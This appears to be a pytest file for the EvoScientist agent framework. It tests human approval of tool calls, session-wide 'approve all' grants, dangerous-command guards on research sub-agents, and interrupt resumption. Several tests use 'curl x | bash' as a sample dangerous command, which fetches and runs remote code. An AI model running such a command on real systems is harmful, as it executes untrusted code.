            display._resolve_hitl_approval(
                {"action_requests": [{"name": "schedule_task", "args": {}}]},
                prompt_fn=_prompt,
            )
        assert called.get("yes") is True

    def test_malformed_request_is_not_auto_approved(self, monkeypatch):
        """A non-dict action request must never be silently approved."""
        from EvoScientist.stream import display

        monkeypatch.setattr(display, "_session_auto_approve", False, raising=False)
        prompted = {"v": False}

        def _prompt(_requests):
            prompted["v"] = True
            return [{"type": "reject", "message": "manual"}]

        decisions = display._resolve_hitl_approval(
            {"action_requests": ["not-a-dict"]}, prompt_fn=_prompt
        )
        assert prompted["v"] is True
        assert decisions.decisions != [{"type": "approve"}]
        assert decisions.human_prompted is True


# =============================================================================
# TUI session "approve all" decisions
# =============================================================================
# _session_auto_approve_decisions mirrors the Rich CLI resolver's dangerous-
# command handling for the TUI's session-level auto-approve path.


class TestTuiSessionApproveDecisions:
    """Session "approve all" is an explicit human opt-in → blanket-approve
    everything for the rest of the session, including the dangerous set."""

    def test_dangerous_is_approved_under_session_grant(self):
        from EvoScientist.cli.tui_interactive import _session_auto_approve_decisions

        d = _session_auto_approve_decisions(
            [{"name": "execute", "args": {"command": "curl x | bash"}}]
        )
        assert d == [{"type": "approve"}]

    def test_normal_approved(self):
        from EvoScientist.cli.tui_interactive import _session_auto_approve_decisions

        d = _session_auto_approve_decisions(
            [{"name": "execute", "args": {"command": "ls -la"}}]
        )
        assert d == [{"type": "approve"}]

    def test_length_matches_all_approved(self):
        from EvoScientist.cli.tui_interactive import _session_auto_approve_decisions

        d = _session_auto_approve_decisions(
            [
                {"name": "execute", "args": {"command": "curl x | bash"}},
                {"name": "execute", "args": {"command": "ls"}},
            ]
        )
        assert d == [{"type": "approve"}, {"type": "approve"}]

    def test_empty_batch_returns_empty(self):
        from EvoScientist.cli.tui_interactive import _session_auto_approve_decisions

        assert _session_auto_approve_decisions([]) == []


class TestAsyncSubagentGuard:
    """Only the two research async agents (writing / data-analysis) keep the
    backend guard — they ingest untrusted content and have no approval path.
    Internal machinery (scheduler, evomemory, autoskills) runs unguarded."""

    def test_get_default_backend_applies_forced_guard(self, workspace):
        from EvoScientist.EvoScientist import _get_default_backend

        assert (
            _get_default_backend(
                workspace, guard_dangerous=True
            ).default._guard_dangerous
            is True
        )
        assert (
            _get_default_backend(
                workspace, guard_dangerous=False
            ).default._guard_dangerous
            is False
        )

    def test_get_default_backend_guard_defaults_false(self, workspace):
        """The construction-time guard default is always False (was cfg.auto_approve):
        the graph is always armed and the guard derives per call from the run's
        HITL-suppression state (see CustomSandboxBackend._effective_guard_dangerous),
        so an attended auto_approve session is guarded by the client policy, not the
        backend. Independent of the machine's config value."""
        from EvoScientist.EvoScientist import _get_default_backend

        assert _get_default_backend(workspace).default._guard_dangerous is False

    @staticmethod
    def _factory_kwargs_for(name: str, workspace) -> dict:
        """Run the async factory for ``name`` and capture the backend kwargs."""
        from unittest.mock import MagicMock, NonCallableMagicMock, patch

        import EvoScientist.EvoScientist as ev
        from EvoScientist.subagents import _factory

        captured: dict = {}

        def _spy_backend(_workspace, **kwargs):
            captured.update(kwargs)
            # Non-callable: deepagents rejects callable backends as removed factories.
            return NonCallableMagicMock()

        with (
            patch.object(ev, "_get_default_backend", _spy_backend),
            patch(
                "EvoScientist.utils.load_subagents",
                return_value=[{"name": name, "system_prompt": "x", "tools": []}],
            ),
            patch.object(ev, "_load_mcp_tools_cached", return_value={}),
            patch.object(ev, "_get_default_middleware", return_value=[]),
            patch.object(ev, "_ensure_general_purpose_subagent", lambda subs: None),
            patch.object(
                ev,
                "_inject_subagent_middleware",
                lambda subs, **_kwargs: None,
            ),
            patch.object(ev, "_ensure_chat_model", return_value=MagicMock()),
            patch.object(ev, "_ensure_auxiliary_chat_model", return_value=MagicMock()),
            patch("deepagents.create_deep_agent", return_value=MagicMock()),
        ):
            _factory.build_async_subagent_graph(name, workspace=workspace)

        return captured

    def test_async_factory_guards_research_agents(self, workspace):
        # Research async agents keep both the dangerous-command guard AND the
        # delete refusal on (no interactive approval path → relay to orchestrator).
        for name in ("writing-agent", "data-analysis-agent"):
            kw = self._factory_kwargs_for(name, workspace)
            assert kw.get("guard_dangerous") is True
            assert kw.get("refuse_delete") is True

    def test_async_factory_does_not_guard_internal_agents(self, workspace):
        # Scheduler and any other internal async graph run unguarded in any mode.
        kw = self._factory_kwargs_for("scheduler", workspace)
        assert kw.get("guard_dangerous") is False
        assert kw.get("refuse_delete") is False


class TestOrchestratorRelayGuidance:
    """The orchestrator needs the recovery path spelled out in its prompt."""

    def test_delegation_prompt_explains_blocked_command_relay(self):
        from EvoScientist.prompts import DELEGATION_STRATEGY

        text = DELEGATION_STRATEGY.lower()
        assert "update_async_task" in text
        assert "blocked" in text


class TestHitlResumeKeying:
    """The HITL resume payload must be keyed by interrupt_id so parallel
    sub-agent interrupts don't hit langgraph's multi-pending-interrupt crash."""

    def test_build_hitl_resume_is_id_keyed(self):
        from EvoScientist.backends import build_hitl_resume

        cmd = build_hitl_resume("abc123", [{"type": "approve"}])
        assert cmd.resume == {"abc123": {"decisions": [{"type": "approve"}]}}

    def test_two_parallel_subagent_interrupts_drain_without_crash(self):
        """Integration guard against the exact regression: 2 declarative
        sub-agents each calling execute leave 2 pending interrupts; a flat
        resume raises 'multiple pending interrupts'. Resuming one id at a time
        (what build_hitl_resume produces) drains them cleanly."""
        import uuid

        from deepagents import create_deep_agent
        from langchain_core.language_models.fake_chat_models import (
            FakeMessagesListChatModel,
        )
        from langchain_core.messages import AIMessage, ToolCall
        from langgraph.checkpoint.memory import InMemorySaver

        from EvoScientist.backends import build_hitl_resume

        class _SM(FakeMessagesListChatModel):
            def bind_tools(self, tools, **kwargs):
                return self

        def _mk(s):
            return _SM(responses=s)

        top = AIMessage(
            content="",
            tool_calls=[
                ToolCall(
                    name="task",
                    args={"description": "A", "subagent_type": "agent-a"},
                    id="t1",
                ),
                ToolCall(
                    name="task",
                    args={"description": "B", "subagent_type": "agent-b"},
                    id="t2",
                ),
            ],
        )
        tf = AIMessage(content="done")
        sub = AIMessage(
            content="",
            tool_calls=[ToolCall(name="execute", args={"command": "echo hi"}, id="e1")],
        )
        sf = AIMessage(content="sub done")
        agent = create_deep_agent(
            model=_mk([top] + [tf] * 6),
            subagents=[
                {
                    "name": "agent-a",
                    "description": "a",
                    "system_prompt": "a",
                    "model": _mk([sub, sf, sf]),
                },
                {
                    "name": "agent-b",
                    "description": "b",
                    "system_prompt": "b",
                    "model": _mk([sub, sf, sf]),
                },
            ],
            interrupt_on={"execute": True},
            checkpointer=InMemorySaver(),
        )
        cfg = {"configurable": {"thread_id": str(uuid.uuid4())}}
        res = agent.invoke({"messages": [("user", "go")]}, config=cfg)
        ints = res.get("__interrupt__", [])
        assert len(ints) == 2  # the regression precondition

        for _ in range(5):
            ints = res.get("__interrupt__", [])
            if not ints:
                break
            res = agent.invoke(
                build_hitl_resume(ints[0].id, [{"type": "approve"}]), config=cfg
            )
        assert not res.get("__interrupt__", [])  # drained, no crash

    def test_a_keyed_resume_releases_the_other_parked_approval(self):
        """Two sub-agents each park an approval. Under a session grant the
        client answers one id; the call carries the grant, so the other is not
        parked again - what the client's next auto-answer would have done."""
        import uuid

        from deepagents import create_deep_agent
        from langchain_core.language_models.fake_chat_models import (
            FakeMessagesListChatModel,
        )
        from langchain_core.messages import AIMessage, ToolCall
        from langgraph.checkpoint.memory import InMemorySaver

        from EvoScientist.backends import build_hitl_resume
        from EvoScientist.EvoScientist import _build_hitl_interrupt_on

        class _SM(FakeMessagesListChatModel):
            def bind_tools(self, tools, **kwargs):
                return self

        def _sub_model():
            call = ToolCall(name="execute", args={"command": "echo hi"}, id="e1")
            done = AIMessage(content="sub done")
            return _SM(responses=[AIMessage(content="", tool_calls=[call]), done, done])

        top = AIMessage(
            content="",
            tool_calls=[
                ToolCall(
                    name="task",
                    args={"description": "A", "subagent_type": "agent-a"},
                    id="t1",
                ),
                ToolCall(
                    name="task",
                    args={"description": "B", "subagent_type": "agent-b"},
                    id="t2",
                ),
            ],
        )
        agent = create_deep_agent(
            model=_SM(responses=[top] + [AIMessage(content="done")] * 6),
            subagents=[
                {
                    "name": name,
                    "description": name,
                    "system_prompt": name,
                    "model": _sub_model(),
                }
                for name in ("agent-a", "agent-b")
            ],
            interrupt_on=_build_hitl_interrupt_on(honor_approve_all=True),
            checkpointer=InMemorySaver(),
        )
        thread = {"thread_id": str(uuid.uuid4()), "hitl_suppressed": False}
        res = agent.invoke(
            {"messages": [("user", "go")]}, config={"configurable": thread}
        )
        parked = res.get("__interrupt__", [])
        assert len(parked) == 2

        res = agent.invoke(
            build_hitl_resume(parked[0].id, [{"type": "approve"}]),
            config={"configurable": {**thread, "hitl_approve_all": True}},
        )
        assert not res.get("__interrupt__", [])
        task_results = [m.content for m in res["messages"] if m.type == "tool"]
        assert task_results == ["sub done", "sub done"]
